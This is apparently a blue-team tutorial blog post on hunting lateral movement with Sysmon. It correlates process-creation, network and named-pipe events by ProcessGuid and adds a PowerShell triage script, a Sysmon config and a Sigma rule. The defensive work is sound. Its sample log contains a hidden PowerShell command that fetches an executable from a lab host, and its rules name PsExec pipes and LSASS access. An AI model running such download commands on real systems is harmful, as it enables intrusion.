---
title: "CyberDefenders — Sysmon Process Trees & Lateral Movement Hunting"
description: "Tracing parent-child process lineages (Event ID 1), network connections (Event ID 3), and WMI/named-pipe telemetry using Sysmon."
pubDate: "2025-10-21"
slug: "blueteam-sysmon-process-tree-and-lateral-hunting"
category: "Forensics"
series: "blueteam"
seriesOrder: 3
difficulty: "Intermediate"
tags: ["cyberdefenders", "blue-team", "sysmon", "windows-logs", "threat-hunting", "forensics", "sql-injection"]
featured: false
comments: true
readingTime: 4
---

Yahallo — **SuiiKawaii** here! 👋✨ When an attacker pivots laterally across Windows hosts using WMI, SMB named pipes, or WinRM, disk artifacts can be wiped in seconds—but **Sysmon** leaves a razor-sharp execution graph behind. Today we'll look at how to correlate Sysmon **Event ID 1, 3, and 17/18** using `ProcessGuid` to reconstruct lateral movement chains without falling into PID-reuse traps.

![Suisei Intro](/assets/images/picoctf/suisei-6.gif)

---

## Why `ProcessGuid` Beats Raw PIDs

Windows aggressively recycles numeric Process IDs (`ProcessId`). Over a multi-hour incident, PID `4120` might belong to a benign `svchost.exe` at 09:00 and a short-lived `whoami.exe` spawned by `wmiprvse.exe` at 14:12.

Sysmon solves this by minting a globally unique **`ProcessGuid`** for every process start (Event ID 1) and embedding that same `ProcessGuid` in downstream events: network connections (**Event ID 3**), file creations (**Event ID 11**), process access (**Event ID 10**), and named pipe events (**Event IDs 17 and 18**). Every child process also records `ParentProcessGuid`, letting you walk an exact lineage tree from initial beacon or remote execution down to credential access.

---

## Lateral Movement Parent-Child Fingerprints

Remote execution techniques have distinct Windows service ancestors that rarely spawn interactive shells in normal user workflows:

- **WMI (`wmic` / `Invoke-CimMethod`):** `WmiPrvSE.exe` (normally spawned by `svchost.exe -k DcomLaunch`) spawns `cmd.exe`, `powershell.exe`, or `rundll32.exe` under the remote caller's `LogonId`.
- **PsExec / Service Creation:** `services.exe` spawns a randomly named service binary or `PSEXESVC.exe`, paired with **Event 17/18** showing named pipes like `\PSEXESVC` or `\svcctl`, followed by a child shell.
- **WinRM / PowerShell Remoting:** `svchost.exe` (`WinRM`) hands off to `wsmprovhost.exe`, which executes scripts or spawns child binaries.
- **Scheduled Tasks (`schtasks /create` / `atsvc`):** `svchost.exe -k netsvcs -s Schedule` spawns the attacker payload at trigger time.

---

## Correlating Event 1, 3, and 17 in a Real Trace

Here is a sanitized correlation slice showing a WMI-initiated lateral jump followed by an outbound staging socket, all linked by `ProcessGuid`:

```json
[
  {
    "EventID": 1,
    "UtcTime": "2025-10-21 06:18:04.112",
    "Image": "C:\\Windows\\System32\\cmd.exe",
    "CommandLine": "cmd.exe /Q /c powershell -nop -w hidden -c \"IWR http://10.10.14.9:8000/a.exe -OutFile C:\\Windows\\Temp\\svcupd.exe\"",
    "ProcessGuid": "{A1B2C3D4-0001-68F7-1102-000000001900}",
    "ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
    "ParentProcessGuid": "{A1B2C3D4-0001-68F7-09F1-000000001900}",
    "User": "CORP\\svc_backup",
    "LogonId": "0x18e42a"
  },
  {
    "EventID": 3,
    "UtcTime": "2025-10-21 06:18:05.489",
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "ProcessGuid": "{A1B2C3D4-0001-68F7-1109-000000001900}",
    "Protocol": "tcp",
    "SourceIp": "10.10.20.45",
    "DestinationIp": "10.10.14.9",
    "DestinationPort": 8000
  },
  {
    "EventID": 17,
    "UtcTime": "2025-10-21 06:19:12.044",
    "Image": "C:\\Windows\\System32\\svcupd.exe",
    "PipeName": "\\mojo.5688.8052.1838949397",
    "ProcessGuid": "{A1B2C3D4-0001-68F7-1144-000000001900}"
  }
]
```

Notice how `cmd.exe` inherits `ParentImage: WmiPrvSE.exe` under `CORP\svc_backup`—a classic indicator of compromised service credentials used for WMI execution—and the child `powershell.exe` immediately triggers an Event 3 connection to `10.10.14.9:8000`.

---

## Automated Process-Tree & Socket Pivoting in PowerShell

During triage on an `.evtx` export, you can build a fast lookup table keyed by `ProcessGuid` to print the parent chain alongside any Event 3 sockets opened by those processes:

```powershell
$sysmon = Get-WinEvent -FilterHashtable @{
    Path = '.\Microsoft-Windows-Sysmon%4Operational.evtx'
    Id   = 1, 3
}

$procs = @{}
$conns = @()

foreach ($ev in $sysmon) {
    $xml = [xml]$ev.ToXml()
    $map = @{}
    foreach ($d in $xml.Event.EventData.Data) { $map[$d.Name] = $d.'#text' }

    if ($ev.Id -eq 1) { $procs[$map['ProcessGuid']] = $map }
    elseif ($ev.Id -eq 3) { $conns += $map }
}

# Surface child processes spawned by remote-exec parents and any outbound sockets
$remoteParents = 'WmiPrvSE.exe|wsmprovhost.exe|PSEXESVC.exe|services.exe'
$procs.Values | Where-Object { $_.ParentImage -match $remoteParents -and $_.Image -match 'cmd\.exe|powershell\.exe|rundll32\.exe' } |
ForEach-Object {
    $guid = $_.ProcessGuid
    $sockets = $conns | Where-Object { $_.ProcessGuid -eq $guid } | ForEach-Object { "$($_.DestinationIp):$($_.DestinationPort)" }
    [PSCustomObject]@{
        UtcTime     = $_.UtcTime
        User        = $_.User
        Parent      = Split-Path $_.ParentImage -Leaf
        CommandLine = $_.CommandLine
        ProcessGuid = $guid
        Sockets     = ($sockets -join ', ')
    }
} | Format-Table -AutoSize
```

---

## Tuned Sysmon Config & Sigma Detection

Logging every `ProcessAccess` (Event 10) or `PipeEvent` (17/18) unfiltered will bury your SIEM in noise from browsers and AV agents. Scope Sysmon rules to high-value targets like `lsass.exe` and known lateral-movement pipes, then pair with Sigma rules for parent-child anomalies:

```xml
<Sysmon schemaversion="4.90">
  <EventFiltering>
    <RuleGroup name="LSASS_Access" groupRelation="or">
      <ProcessAccess onmatch="include">
        <TargetImage condition="is">C:\Windows\System32\lsass.exe</TargetImage>
      </ProcessAccess>
    </RuleGroup>
    <RuleGroup name="Lateral_Pipes" groupRelation="or">
      <PipeEvent onmatch="include">
        <PipeName condition="contains any">\PSEXESVC;\paexec;\remcom;\csexec</PipeName>
      </PipeEvent>
    </RuleGroup>
  </EventFiltering>
</Sysmon>
```

```yaml
title: Remote Execution Host Spawning Command Interpreter
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith:
      - '\WmiPrvSE.exe'
      - '\wsmprovhost.exe'
      - '\PSEXESVC.exe'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\mshta.exe'
      - '\wscript.exe'
  condition: selection_parent and selection_child
level: high
```

Always baseline legitimate management tools (SCCM/MECM, Ansible over WinRM, monitoring agents) using `ParentCommandLine` or `User` exclusions rather than silencing the entire parent binary.

---

## Thanks for reading!

Keep chasing those `ProcessGuid` threads — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/advice/suihi.gif)
